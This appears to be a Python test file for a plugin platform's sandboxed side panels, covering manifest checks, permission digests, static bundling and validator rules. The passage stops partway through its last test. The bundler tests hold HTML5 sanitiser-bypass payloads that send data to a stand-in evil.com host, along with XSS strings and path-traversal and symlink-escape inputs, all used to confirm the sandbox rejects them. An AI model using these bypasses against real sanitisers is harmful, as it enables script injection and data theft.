"""Tests for sandboxed plugin panels: manifest, permissions digest, static bundling, store index and V12/V13 checks."""
from __future__ import annotations

import base64
import hashlib
import json
import tempfile
import unittest
from pathlib import Path
from typing import Any
from unittest import mock

from support import local_dirs

from covey.core import plugin_manifest, plugin_panel, plugin_store
from covey.service import plugin_dev

# Minimal valid 1x1 transparent PNG bytes.
TINY_PNG = (
    b"\x89PNG\r\n\x1a\n\x00\x00\x00\rIHDR\x00\x00\x00\x01\x00\x00\x00\x01"
    b"\x08\x06\x00\x00\x00\x1f\x15\xc4\x89\x00\x00\x00\rIDATx\x9cc`\x00\x01"
    b"\x00\x00\x05\x00\x01\r\n-\xb4\x00\x00\x00\x00IEND\xaeB`\x82"
)


def _panel_entry(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "id": "review",
        "title": "改动审阅",
        "description": "展示当前话题分支的文件 diff 与行内评论",
        "icon": "git-pull-request",
        "entry": "panels/review/index.html",
    }
    base.update(overrides)
    return base


def _manifest_dict(**overrides: Any) -> dict[str, Any]:
    base: dict[str, Any] = {
        "manifest_version": 1,
        "id": "diff-panel",
        "name": "改动审阅",
        "version": "1.0.0",
        "description": "话题右侧栏改动审阅面板",
        "publisher": "Community",
        "homepage": "",
        "license": "MIT",
        "official_protocol": True,
        "risk_notice": "",
        "engines": {"covey": ">=0.3.0", "plugin_protocol": 1},
        "runtime": None,
        "contributes": {
            "panels": [_panel_entry()],
        },
        "permissions": {
            "network_hosts": [],
            "local_data": False,
            "connections": [],
            "write_confirmation": "confirm_always",
            "risk_level": "low",
            "panel_open": True,
            "summary": ["可以在话题右侧栏打开它的改动审阅面板"],
        },
    }
    base.update(overrides)
    return base


class PanelManifestTests(unittest.TestCase):
    def test_valid_panel_defaults_and_capability_slot_registration(self) -> None:
        self.assertIn("panels", plugin_manifest.CAPABILITY_SLOTS)
        self.assertIn("panels", plugin_manifest.KNOWN_CONTRIBUTES_KEYS)

        mf = plugin_manifest.parse_manifest_dict(_manifest_dict())
        self.assertEqual(mf.slots, ("panels",))
        self.assertEqual(plugin_manifest.display_capabilities(mf.contributes()), ["panels"])
        self.assertEqual(len(mf.panels), 1)
        panel = mf.panels[0]
        self.assertEqual(panel.id, "review")
        self.assertEqual(panel.assets_dir, "panels/review")
        self.assertEqual(panel.placement, "topic_rail")
        self.assertEqual(panel.rpc_backend, "none")
        self.assertEqual(panel.mcp_server, "")
        self.assertEqual(panel.trigger_tools, ())
        self.assertFalse(panel.auto_open)
        self.assertEqual(panel.scopes, ("topic",))

    def test_panel_count_id_and_forbidden_keys_rejected(self) -> None:
        too_many = [_panel_entry(id=f"p{i}", entry=f"panels/p{i}/index.html") for i in range(5)]
        with self.assertRaisesRegex(plugin_manifest.ManifestError, "最多声明 4 个面板"):
            plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": too_many}))

        for bad_id in ("", "BadId", "a" * 33, "-start"):
            with self.subTest(bad_id=bad_id):
                with self.assertRaises(plugin_manifest.ManifestError):
                    plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": [_panel_entry(id=bad_id)]}))

        dup = [_panel_entry(id="dup"), _panel_entry(id="dup", entry="panels/dup2/index.html")]
        with self.assertRaisesRegex(plugin_manifest.ManifestError, "重复"):
            plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": dup}))

        for key in sorted(plugin_manifest.PANEL_FORBIDDEN_KEYS):
            with self.subTest(forbidden=key):
                bad_entry = _panel_entry(**{key: "x"})
                with self.assertRaisesRegex(plugin_manifest.ManifestError, f"禁止声明 {key}"):
                    plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": [bad_entry]}))

    def test_panel_path_traversal_assets_dir_and_backend_constraints(self) -> None:
        bad_entries = (
            "/etc/passwd.html",
            "../panels/review/index.html",
            "panels/../secret.html",
            "panels/.hidden/index.html",
            "panels/review/app.js",
            "assets/review/index.html",
            "panels/review/index .html",
        )
        for bad_path in bad_entries:
            with self.subTest(entry=bad_path):
                with self.assertRaises(plugin_manifest.ManifestError):
                    plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": [_panel_entry(entry=bad_path)]}))

        with self.assertRaisesRegex(plugin_manifest.ManifestError, "必须覆盖入口文件"):
            plugin_manifest.parse_manifest_dict(
                _manifest_dict(contributes={"panels": [_panel_entry(assets_dir="panels/other")]})
            )

        with self.assertRaisesRegex(plugin_manifest.ManifestError, "必须声明 runtime"):
            plugin_manifest.parse_manifest_dict(
                _manifest_dict(contributes={"panels": [_panel_entry(rpc_backend="plugin_rpc")]})
            )

        with self.assertRaisesRegex(plugin_manifest.ManifestError, "必须指定 mcp_server"):
            plugin_manifest.parse_manifest_dict(
                _manifest_dict(contributes={"panels": [_panel_entry(rpc_backend="mcp")]})
            )

        with self.assertRaisesRegex(plugin_manifest.ManifestError, "必须指定 mcp_server"):
            plugin_manifest.parse_manifest_dict(
                _manifest_dict(contributes={"panels": [_panel_entry(trigger_tools=["refresh_diff"])]})
            )

        with self.assertRaisesRegex(plugin_manifest.ManifestError, "只允许"):
            plugin_manifest.parse_manifest_dict(
                _manifest_dict(contributes={"panels": [_panel_entry(scopes=["butler"])]})
            )


class PanelPermissionsDigestTests(unittest.TestCase):
    def test_existing_plugin_digest_is_byte_for_byte_unchanged(self) -> None:
        legacy_perms = {
            "network_hosts": ["api.example.com"],
            "local_data": True,
            "connections": [],
            "write_confirmation": "confirm_external",
            "risk_level": "low",
            "summary": ["调用示例接口完成只读查询"],
        }
        expected_normalized = {
            "connections": [],
            "local_data": True,
            "network_hosts": ["api.example.com"],
            "risk_level": "low",
            "summary": ["调用示例接口完成只读查询"],
            "write_confirmation": "confirm_external",
        }
        expected_digest = hashlib.sha256(
            json.dumps(expected_normalized, ensure_ascii=False, sort_keys=True, separators=(",", ":")).encode("utf-8")
        ).hexdigest()

        legacy_manifest = _manifest_dict(
            contributes={"declarative": {"skills": [], "prompts": []}},
            permissions=legacy_perms,
        )
        mf_legacy = plugin_manifest.parse_manifest_dict(legacy_manifest)
        self.assertEqual(mf_legacy.permissions_digest, expected_digest)
        self.assertEqual(plugin_manifest.permissions_digest(legacy_perms), expected_digest)

        explicit_false_perms = {
            **legacy_perms,
            "panel_open": False,
            "panel_topic_read": False,
            "panel_confirm_steer": False,
            "topic_backend_steer": False,
        }
        mf_false = plugin_manifest.parse_manifest_dict(
            _manifest_dict(contributes={"declarative": {"skills": [], "prompts": []}}, permissions=explicit_false_perms)
        )
        self.assertEqual(mf_false.permissions_digest, expected_digest)
        self.assertNotIn("panel_open", mf_false.permissions.to_dict())

    def test_four_panel_grants_and_panel_boundary_changes_expand_permissions(self) -> None:
        base_data = _manifest_dict(
            contributes={"declarative": {"skills": [], "prompts": []}},
            permissions={
                "network_hosts": [],
                "local_data": False,
                "connections": [],
                "write_confirmation": "confirm_always",
                "risk_level": "low",
                "summary": ["基础只读能力"],
            },
        )
        mf_base = plugin_manifest.parse_manifest_dict(base_data)

        for grant in ("panel_open", "panel_topic_read", "panel_confirm_steer", "topic_backend_steer"):
            with self.subTest(grant=grant):
                upgraded = _manifest_dict(
                    contributes={"declarative": {"skills": [], "prompts": []}},
                    permissions={**base_data["permissions"], grant: True},
                )
                mf_up = plugin_manifest.parse_manifest_dict(upgraded)
                self.assertNotEqual(mf_base.permissions_digest, mf_up.permissions_digest)
                diff = plugin_manifest.diff_permissions(mf_base.permissions.to_dict(), mf_up.permissions.to_dict())
                self.assertTrue(diff["expanded"])
                self.assertEqual(diff["added_grants"], [grant])
                self.assertIn(plugin_manifest.GRANT_NOTES[grant], diff["added_summary"])

        # Pure cosmetic changes (title/description/icon) must not change digest or trigger expansion.
        mf_v1 = plugin_manifest.parse_manifest_dict(_manifest_dict())
        cosmetic = _manifest_dict(
            contributes={"panels": [_panel_entry(title="审阅视图", description="更新描述文案", icon="code")]}
        )
        mf_cosmetic = plugin_manifest.parse_manifest_dict(cosmetic)
        self.assertEqual(mf_v1.permissions_digest, mf_cosmetic.permissions_digest)
        diff_cosmetic = plugin_manifest.diff_permissions(
            mf_v1.permissions.to_dict(),
            mf_cosmetic.permissions.to_dict(),
            old_panels=mf_v1.panels,
            new_panels=mf_cosmetic.panels,
        )
        self.assertFalse(diff_cosmetic["expanded"])

        # Changing entry / assets_dir or expanding backend / auto_open must expand digest & diff.
        moved = _manifest_dict(contributes={"panels": [_panel_entry(entry="panels/review/v2.html")]})
        mf_moved = plugin_manifest.parse_manifest_dict(moved)
        self.assertNotEqual(mf_v1.permissions_digest, mf_moved.permissions_digest)
        diff_moved = plugin_manifest.diff_permissions(
            mf_v1.permissions.to_dict(),
            mf_moved.permissions.to_dict(),
            old_panels=mf_v1.panels,
            new_panels=mf_moved.panels,
        )
        self.assertTrue(diff_moved["expanded"])
        self.assertEqual(diff_moved["panel_entry_changed"], ["review"])

        with_mcp = _manifest_dict(
            contributes={
                "panels": [
                    _panel_entry(
                        rpc_backend="mcp",
                        mcp_server="review-mcp",
                        trigger_tools=["refresh_diff"],
                        auto_open=True,
                    )
                ],
                "mcp_servers": [
                    {
                        "id": "review-mcp",
                        "transport": "stdio",
                        "command": "${plugin_dir}/server/mcp.py",
                        "args": [],
                    }
                ],
            }
        )
        mf_mcp = plugin_manifest.parse_manifest_dict(with_mcp)
        self.assertNotEqual(mf_v1.permissions_digest, mf_mcp.permissions_digest)
        diff_mcp = plugin_manifest.diff_permissions(
            mf_v1.permissions.to_dict(),
            mf_mcp.permissions.to_dict(),
            old_panels=mf_v1.panels,
            new_panels=mf_mcp.panels,
        )
        self.assertTrue(diff_mcp["expanded"])
        self.assertEqual(diff_mcp["panel_backend_expanded"], ["review"])


class PanelMcpDeclarationTests(unittest.TestCase):
    def test_mcp_mount_mode_defaults_and_tool_whitelist_filtering(self) -> None:
        data = _manifest_dict(
            contributes={
                "panels": [_panel_entry(rpc_backend="mcp", mcp_server="panel-srv", trigger_tools=["push_state"])],
                "mcp_servers": [
                    {
                        "id": "panel-srv",
                        "transport": "stdio",
                        "command": "${plugin_dir}/server/panel_mcp.py",
                        "tools": [
                            {"name": "get_diff", "visibility": ["panel"], "side_effect": "read_only"},
                            {"name": "save_draft", "visibility": ["panel"], "side_effect": "write"},
                            {"name": "push_state", "visibility": ["panel", "model"], "side_effect": "read_only"},
                            {"name": "apply_fix", "visibility": ["model"]},
                        ],
                    },
                    {
                        "id": "plain-srv",
                        "transport": "stdio",
                        "command": "${plugin_dir}/server/plain_mcp.py",
                    },
                ],
            }
        )
        mf = plugin_manifest.parse_manifest_dict(data)
        by_id = {srv.id: srv for srv in mf.mcp_servers}
        self.assertEqual(by_id["panel-srv"].mount_mode, "on_demand")
        self.assertFalse(by_id["panel-srv"].mount_mode_explicit)
        self.assertEqual(by_id["plain-srv"].mount_mode, "always")
        self.assertEqual(by_id["panel-srv"].panel_read_only_tools(), ("get_diff", "push_state"))
        self.assertEqual(by_id["panel-srv"].panel_tools(), ("get_diff", "save_draft", "push_state"))
        self.assertEqual(by_id["panel-srv"].model_tools(), ("push_state", "apply_fix"))
        # Omitted side_effect defaults conservatively to "write".
        apply_fix = next(t for t in by_id["panel-srv"].tools if t.name == "apply_fix")
        self.assertFalse(apply_fix.is_read_only)

        bad_mode = _manifest_dict(
            contributes={
                "declarative": {"skills": [], "prompts": []},
                "mcp_servers": [
                    {
                        "id": "bad-srv",
                        "transport": "stdio",
                        "command": "${plugin_dir}/server/mcp.py",
                        "mount_mode": "manual",
                    }
                ],
            }
        )
        with self.assertRaisesRegex(plugin_manifest.ManifestError, "mount_mode"):
            plugin_manifest.parse_manifest_dict(bad_mode)


class PanelBundleAssemblerTests(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve()
        self.plugin_dir = self.root / "plugin"
        self.panel_dir = self.plugin_dir / "panels" / "review"
        self.panel_dir.mkdir(parents=True)

    def _spec(self, **overrides: Any) -> plugin_manifest.PanelEntrySpec:
        defaults: dict[str, Any] = {
            "id": "review",
            "title": "改动审阅",
            "description": "改动审阅面板",
            "icon": "code",
            "entry": "panels/review/index.html",
            "assets_dir": "panels/review",
        }
        defaults.update(overrides)
        return plugin_manifest.PanelEntrySpec(**defaults)

    def test_inline_css_js_and_png_with_sha256_and_script_escape(self) -> None:
        (self.panel_dir / "icon.png").write_bytes(TINY_PNG)
        (self.panel_dir / "style.css").write_text(
            '.hero { background: url("./icon.png"); }\n/* </style> guard */\n',
            encoding="utf-8",
        )
        (self.panel_dir / "app.js").write_text(
            '// 合法单行注释不应误报\n'
            'const item = { location: "src/a.py" };\n'
            'const safe = "</script><img onerror=alert(1)> <!-- comment -->";\n'
            'console.log(item.location, safe);\n',
            encoding="utf-8",
        )
        (self.panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><head><meta charset="utf-8" />'
            '<link rel="stylesheet" href="./style.css" /></head>'
            '<body><img src="./icon.png" alt="ok" /><script src="./app.js"></script></body></html>',
            encoding="utf-8",
        )

        bundle = plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())
        self.assertEqual(set(bundle), {"sha256", "html"})
        html_text = bundle["html"]
        self.assertEqual(bundle["sha256"], hashlib.sha256(html_text.encode("utf-8")).hexdigest())
        self.assertIn("data:image/png;base64,", html_text)
        self.assertNotIn('href="./style.css"', html_text)
        self.assertNotIn('src="./app.js"', html_text)
        # Verify </script> and </style> closing-tag escape inside inlined JS/CSS.
        self.assertIn(r"<\/script>", html_text)
        self.assertIn(r"<\!-- comment -->", html_text)
        self.assertIn(r"<\/style>", html_text)
        self.assertEqual(html_text.lower().count("</script>"), 1)
        self.assertEqual(html_text.lower().count("</style>"), 1)

    def test_blocks_path_traversal_and_symlink_escape(self) -> None:
        (self.plugin_dir / "secret.js").write_text("const secret = 1;\n", encoding="utf-8")
        (self.panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><script src="../../secret.js"></script></body></html>',
            encoding="utf-8",
        )
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "越出"):
            plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())

        outside = self.root / "outside.js"
        outside.write_text("const x = 1;\n", encoding="utf-8")
        (self.panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><script src="./link.js"></script></body></html>',
            encoding="utf-8",
        )
        (self.panel_dir / "link.js").symlink_to(outside)
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "符号链接"):
            plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())

        # Direct read_panel_file also blocks symlink via O_NOFOLLOW.
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "符号链接"):
            plugin_panel.read_panel_file(self.plugin_dir, "panels/review", "panels/review/link.js")

    def test_blocks_over_512kib_bundle_and_disallowed_extensions(self) -> None:
        # 400 KiB raw PNG passes single-file limit (512 KiB) but base64 expansion pushes assembled HTML over 512 KiB.
        big_png = TINY_PNG + (b"\x00" * (410 * 1024))
        (self.panel_dir / "big.png").write_bytes(big_png)
        (self.panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><img src="./big.png" /></body></html>',
            encoding="utf-8",
        )
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "512 KiB"):
            plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())

        (self.panel_dir / "big.png").unlink()
        (self.panel_dir / "helper.py").write_text("print(1)\n", encoding="utf-8")
        (self.panel_dir / "index.html").write_text("<!DOCTYPE html><html><body>ok</body></html>", encoding="utf-8")
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "白名单"):
            plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())

        # Over 32 files in one panel is rejected.
        (self.panel_dir / "helper.py").unlink()
        for idx in range(33):
            (self.panel_dir / f"d{idx}.json").write_text("{}", encoding="utf-8")
        with self.assertRaisesRegex(plugin_panel.PanelBundleError, "超过上限 32"):
            plugin_panel.scan_panel_dir(self.plugin_dir, "panels/review")

        # Across multiple panels, total static size > 2 MiB is rejected by validate_panel_assets.
        multi_root = self.root / "multi"
        panels_decl = []
        for idx in range(4):
            pdir = multi_root / "panels" / f"p{idx}"
            pdir.mkdir(parents=True)
            (pdir / "index.html").write_text("<!DOCTYPE html><html><body>ok</body></html>", encoding="utf-8")
            (pdir / "a.json").write_text('"' + ("x" * (300 * 1024)) + '"', encoding="utf-8")
            (pdir / "b.json").write_text('"' + ("y" * (300 * 1024)) + '"', encoding="utf-8")
            panels_decl.append(_panel_entry(id=f"p{idx}", entry=f"panels/p{idx}/index.html"))
        mf_multi = plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": panels_decl}))
        multi_errors = plugin_panel.validate_panel_assets(multi_root, mf_multi)
        self.assertTrue(any("2 MiB" in err for err in multi_errors), multi_errors)

    def test_blocks_external_links_and_dangerous_apis(self) -> None:
        bad_snippets = (
            ('<a href="https://example.com">x</a>', "外链"),
            ('<script src="//cdn.example.com/a.js"></script>', "外链"),
            ('<iframe src="panels/review/index.html"></iframe>', "<iframe>"),
            ('<meta http-equiv="Content-Security-Policy" content="default-src *">', "http-equiv"),
            ('<button onclick="run()">go</button>', "内联事件"),
            ('<script>eval("1+1")</script>', "eval()"),
            ('<script>new Function("return 1")()</script>', "Function"),
            ('<script>fetch("/api/secret")</script>', "fetch()"),
            ('<script>window.open("about:blank")</script>', "window.open()"),
            ('<script>location.href = "#x"</script>', "location"),
            ('<script>const c = document.cookie;</script>', "document.cookie"),
            ('<script>window.top.postMessage({}, "*")</script>', "window.top"),
            ('<style>@import "./other.css";</style>', "@import"),
        )
        for snippet, expected in bad_snippets:
            with self.subTest(snippet=snippet):
                (self.panel_dir / "index.html").write_text(
                    f"<!DOCTYPE html><html><head></head><body>{snippet}</body></html>",
                    encoding="utf-8",
                )
                with self.assertRaisesRegex(plugin_panel.PanelBundleError, expected):
                    plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())

    def test_blocks_html5_differentials_svg_data_uri_css_escapes_and_allows_standard_svg_xmlns(self) -> None:
        # 1. All HTML5 differential bypasses rejected by BOTH validate_panel_assets and assemble_panel_bundle.
        evil_svg_b64 = base64.b64encode(b'<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>').decode("ascii")
        bypasses = (
            '<!--><script>fetch("https://evil.com")</script>-->',
            '<!-- x --!><script>fetch("https://evil.com")</script>-->',
            '<style/>@import "//evil.com/a.css"; body{background:url("https://evil.com/b.png")}</style>',
            '<script/>fetch("https://evil.com")</script>',
            '<svg><script>&#102;etch("&#104;ttps://evil.com")</script></svg>',
            '<svg><foreignObject><iframe src="https://evil.com"></iframe></foreignObject></svg>',
            '<svg><script href="https://evil.com/a.js"></script></svg>',
            '<script href="https://evil.com/a.js"></script>',
            '<script type="importmap">{"imports":{"a":"https://evil.com/a.js"}}</script>',
            f'<img src="data:image/svg+xml;base64,{evil_svg_b64}" />',
            f'<a href="data:image/svg+xml;base64,{evil_svg_b64}">x</a>',
            '<a href="data:image/png;base64,iVBORw0KGgo=">x</a>',
            '<button formaction="https://evil.com/steal">go</button>',
            '<a href="#ok" ping="https://evil.com/p">go</a>',
            '<img srcset="./ok.png 1x, https://evil.com/x.png 2x" />',
            '<link rel="preload" as="image" imagesrcset="https://evil.com/x.png 1x" />',
            '<table background="https://evil.com/bg.png"></table>',
            '<style>body{background:url("https://evil.com/a)b.png")}</style>',
            '<style>body{background:image-set(url("https://evil.com/a.png") 1x)}</style>',
            '<style>@\\69 mport "./a.css";</style>',
        )
        mf = plugin_manifest.parse_manifest_dict(_manifest_dict())
        for payload in bypasses:
            with self.subTest(payload=payload):
                (self.panel_dir / "index.html").write_text(
                    f"<!DOCTYPE html><html><head></head><body>{payload}</body></html>",
                    encoding="utf-8",
                )
                self.assertTrue(plugin_panel.validate_panel_assets(self.plugin_dir, mf), f"V12 missed {payload}")
                with self.assertRaises(plugin_panel.PanelBundleError, msg=f"RT missed {payload}"):
                    plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())

        # 2. Normal HTML comment is stripped from assembled output; valid standard-xmlns SVG passes both V12 & runtime.
        good_svg = (
            '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" viewBox="0 0 24 24">'
            '<style>.dot { fill: #2c6bed; }</style><circle class="dot" cx="12" cy="12" r="8"/></svg>'
        )
        (self.panel_dir / "icon.svg").write_text(good_svg, encoding="utf-8")
        (self.panel_dir / "index.html").write_text(
            '<!DOCTYPE html><html><body><!-- normal comment --><img src="./icon.svg" alt="icon" /></body></html>',
            encoding="utf-8",
        )
        self.assertEqual(plugin_panel.validate_panel_assets(self.plugin_dir, mf), [])
        bundle = plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())
        self.assertNotIn("normal comment", bundle["html"])
        self.assertIn("data:image/svg+xml;base64,", bundle["html"])

        # 3. Standalone .svg with malicious <style> or non-standard xmlns is rejected.
        (self.panel_dir / "icon.svg").write_text(
            '<svg xmlns="http://www.w3.org/2000/svg"><style>@import "https://evil.com/x.css";</style></svg>',
            encoding="utf-8",
        )
        self.assertTrue(plugin_panel.validate_panel_assets(self.plugin_dir, mf))
        with self.assertRaises(plugin_panel.PanelBundleError):
            plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())

    def test_incremental_assembly_budget_and_file_read_cache_block_amplification(self) -> None:
        tile = TINY_PNG + (b"\x00" * (60 * 1024))
        (self.panel_dir / "tile.png").write_bytes(tile)
        repeated = "".join('<img src="./tile.png" />' for _ in range(40))
        (self.panel_dir / "index.html").write_text(
            f"<!DOCTYPE html><html><body>{repeated}</body></html>",
            encoding="utf-8",
        )
        read_counts: dict[str, int] = {}
        orig_read = plugin_panel.read_panel_file

        def counted_read(plugin_root, assets_dir, rel_path, max_bytes=plugin_manifest.PANEL_MAX_FILE_BYTES):
            read_counts[rel_path] = read_counts.get(rel_path, 0) + 1
            return orig_read(plugin_root, assets_dir, rel_path, max_bytes=max_bytes)

        with mock.patch.object(plugin_panel, "read_panel_file", side_effect=counted_read):
            with self.assertRaisesRegex(plugin_panel.PanelBundleError, "512 KiB"):
                plugin_panel.assemble_panel_bundle(self.plugin_dir, self._spec())
        self.assertEqual(read_counts.get("panels/review/tile.png"), 1)


class PanelStoreTests(unittest.TestCase):
    def test_panel_paths_and_active_panels_index_rebuild(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            root = Path(tmp).resolve()
            data_home = root / "data"
            state_dir = root / "state"
            paths = plugin_store.resolve_paths(data_home=data_home, state_dir=state_dir)

            self.assertEqual(paths.active_panels_dir, data_home / "plugins" / "active-panels")
            self.assertEqual(paths.active_panels_index_file, data_home / "plugins" / "active-panels" / "INDEX.md")
            self.assertEqual(paths.topic_bindings_file, state_dir / "plugins" / "topic-bindings.json")
            self.assertEqual(paths.topic_steers_file, state_dir / "plugins" / "topic-steers.json")
            self.assertEqual(paths.panel_events_sock, state_dir / "plugins" / "panel-events.sock")

            # Enabled panel plugin appears in INDEX.md with ?panel=<pluginId>:<panelId>.
            vdir = paths.plugin_version_dir("diff-panel", "1.0.0")
            vdir.mkdir(parents=True)
            (vdir / plugin_manifest.MANIFEST_FILENAME).write_text(
                json.dumps(_manifest_dict(), ensure_ascii=False),
                encoding="utf-8",
            )
            plugin_store.upsert_installed(paths, "diff-panel", {"current_version": "1.0.0", "enabled": True})

            # Disabled plugin is excluded.
            vdir_off = paths.plugin_version_dir("off-panel", "1.0.0")
            vdir_off.mkdir(parents=True)
            (vdir_off / plugin_manifest.MANIFEST_FILENAME).write_text(
                json.dumps(_manifest_dict(id="off-panel"), ensure_ascii=False),
                encoding="utf-8",
            )
            plugin_store.upsert_installed(paths, "off-panel", {"current_version": "1.0.0", "enabled": False})

            # Enabled plugin without panel_open permission is skipped with warning.
            vdir_denied = paths.plugin_version_dir("no-grant", "1.0.0")
            vdir_denied.mkdir(parents=True)
            denied_mf = _manifest_dict(id="no-grant")
            denied_mf["permissions"]["panel_open"] = False
            (vdir_denied / plugin_manifest.MANIFEST_FILENAME).write_text(
                json.dumps(denied_mf, ensure_ascii=False),
                encoding="utf-8",
            )
            plugin_store.upsert_installed(paths, "no-grant", {"current_version": "1.0.0", "enabled": True})

            res = plugin_store.rebuild_active_panels(paths)
            self.assertEqual(len(res["panels"]), 1)
            self.assertEqual(res["panels"][0]["deep_link"], "?panel=diff-panel:review")
            self.assertEqual(len(res["warnings"]), 1)
            self.assertIn("no-grant", res["warnings"][0])
            index_text = paths.active_panels_index_file.read_text(encoding="utf-8")
            self.assertIn("diff-panel:review", index_text)
            self.assertIn("?panel=diff-panel:review", index_text)
            self.assertNotIn("off-panel", index_text)


class PanelDevTemplateAndRulesTests(unittest.TestCase):
    def setUp(self) -> None:
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.root = Path(tmp.name).resolve()

    def test_panel_scaffold_passes_validate_tests_and_conformance_cleanly(self) -> None:
        created = plugin_dev.scaffold_plugin("demo-panel", template="panel", target_parent=self.root)
        pdir = Path(created["path"])

        val = plugin_dev.validate_plugin(pdir)
        self.assertTrue(val["ok"], val["message"])
        self.assertEqual(val["errors"], [])
        self.assertEqual(val["warnings"], [])

        tested = plugin_dev.run_plugin_tests(pdir)
        self.assertTrue(tested["ok"], tested["output"])

        conf = plugin_dev.run_conformance_checks(pdir)
        self.assertTrue(conf["ok"], conf["message"])
        self.assertTrue(any(c["name"] == "panel_main_bundle" and c["ok"] for c in conf["checks"]))

    def test_v12_and_v13_catch_panel_violations(self) -> None:
        created = plugin_dev.scaffold_plugin("bad-panel", template="panel", target_parent=self.root)
        pdir = Path(created["path"])

        # V12 catches fetch() / external links / over-limit assets.
        app_js = pdir / "panels" / "main" / "app.js"
        orig_js = app_js.read_text(encoding="utf-8")
        app_js.write_text(orig_js + '\nfetch("https://evil.example/leak");\n', encoding="utf-8")
        res_v12 = plugin_dev.validate_plugin(pdir)
        self.assertFalse(res_v12["ok"])
        self.assertTrue(any("[V12]" in err for err in res_v12["errors"]), res_v12["errors"])
        app_js.write_text(orig_js, encoding="utf-8")

        # V13 catches missing panel_open, dangling mcp_server, orphan on_demand, always+eager, and backend steer risk.
        mf_path = pdir / plugin_manifest.MANIFEST_FILENAME
        mf_data = json.loads(mf_path.read_text(encoding="utf-8"))
        mf_data["permissions"]["panel_open"] = False
        mf_data["permissions"]["topic_backend_steer"] = True
        mf_data["permissions"]["network_hosts"] = ["metrics.example.com"]
        mf_data["permissions"]["risk_level"] = "low"
        mf_data["contributes"]["panels"][0]["auto_open"] = True
        mf_data["contributes"]["panels"][0]["mcp_server"] = "missing-mcp"
        mf_data["contributes"]["mcp_servers"] = [
            {
                "id": "orphan-mcp",
                "transport": "stdio",
                "command": "${plugin_dir}/server/mcp.py",
                "mount_mode": "on_demand",
            }
        ]
        (pdir / "server").mkdir(parents=True)
        (pdir / "server" / "mcp.py").write_text("#!/usr/bin/env python3\n", encoding="utf-8")
        mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")

        res_v13 = plugin_dev.validate_plugin(pdir)
        self.assertFalse(res_v13["ok"])
        v13_joined = "\n".join(err for err in res_v13["errors"] if "[V13]" in err)
        self.assertIn("panel_open", v13_joined)
        self.assertIn("auto_open", v13_joined)
        self.assertIn("missing-mcp", v13_joined)
        self.assertIn("orphan-mcp", v13_joined)
        self.assertIn("risk_level 不能低于 medium", v13_joined)

        # V13 catches always+eager on panel MCP, panel-invisible tools for mcp backend, and model-invisible trigger_tools.
        mf_data["permissions"]["panel_open"] = True
        mf_data["permissions"]["risk_level"] = "medium"
        mf_data["contributes"]["panels"][0].update({
            "rpc_backend": "mcp",
            "mcp_server": "panel-mcp",
            "trigger_tools": ["panel_only_tool"],
            "auto_open": True,
        })
        mf_data["contributes"]["mcp_servers"] = [
            {
                "id": "panel-mcp",
                "transport": "stdio",
                "command": "${plugin_dir}/server/mcp.py",
                "mount_mode": "always",
                "eager_hint": "eager",
                "tools": [
                    {"name": "model_only", "visibility": ["model"], "side_effect": "read_only"},
                    {"name": "panel_only_tool", "visibility": ["panel"], "side_effect": "read_only"},
                ],
            }
        ]
        mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")
        res_v13b = plugin_dev.validate_plugin(pdir)
        self.assertFalse(res_v13b["ok"])
        v13b_joined = "\n".join(err for err in res_v13b["errors"] if "[V13]" in err)
        self.assertIn('mount_mode="always"', v13b_joined)
        self.assertIn("model 可见性", v13b_joined)

        # When panel-linked MCP uses always + lazy, V13 emits a warning suggesting on_demand.
        mf_data["contributes"]["mcp_servers"][0]["eager_hint"] = "lazy"
        mf_data["contributes"]["mcp_servers"][0]["tools"] = [
            {"name": "panel_only_tool", "visibility": ["panel", "model"], "side_effect": "read_only"}
        ]
        mf_path.write_text(json.dumps(mf_data, ensure_ascii=False, indent=2), encoding="utf-8")
        res_warn = plugin_dev.validate_plugin(pdir)
        self.assertTrue(res_warn["ok"], res_warn["message"])
        self.assertTrue(any("[V13]" in w and "on_demand" in w for w in res_warn["warnings"]), res_warn["warnings"])

    def test_v13_rejects_empty_or_write_only_panel_mcp_tools_and_newline_panel_title(self) -> None:
        # Newline / control character in panel title is rejected at manifest parse time.
        for bad_title in ("标题\n- 伪造行", "标题\r注入", "标题\x00"):
            with self.subTest(bad_title=bad_title):
                with self.assertRaisesRegex(plugin_manifest.ManifestError, "换行或控制字符"):
                    plugin_manifest.parse_manifest_dict(_manifest_dict(contributes={"panels": [_panel_entry(title=bad_title)]}))

        created = plugin_dev.scaffold_plugin("v13-ro-check", template="panel", target_parent=self.root)
        pdir = Path(created["path"])
        (pdir / "server").mkdir(parents=True)
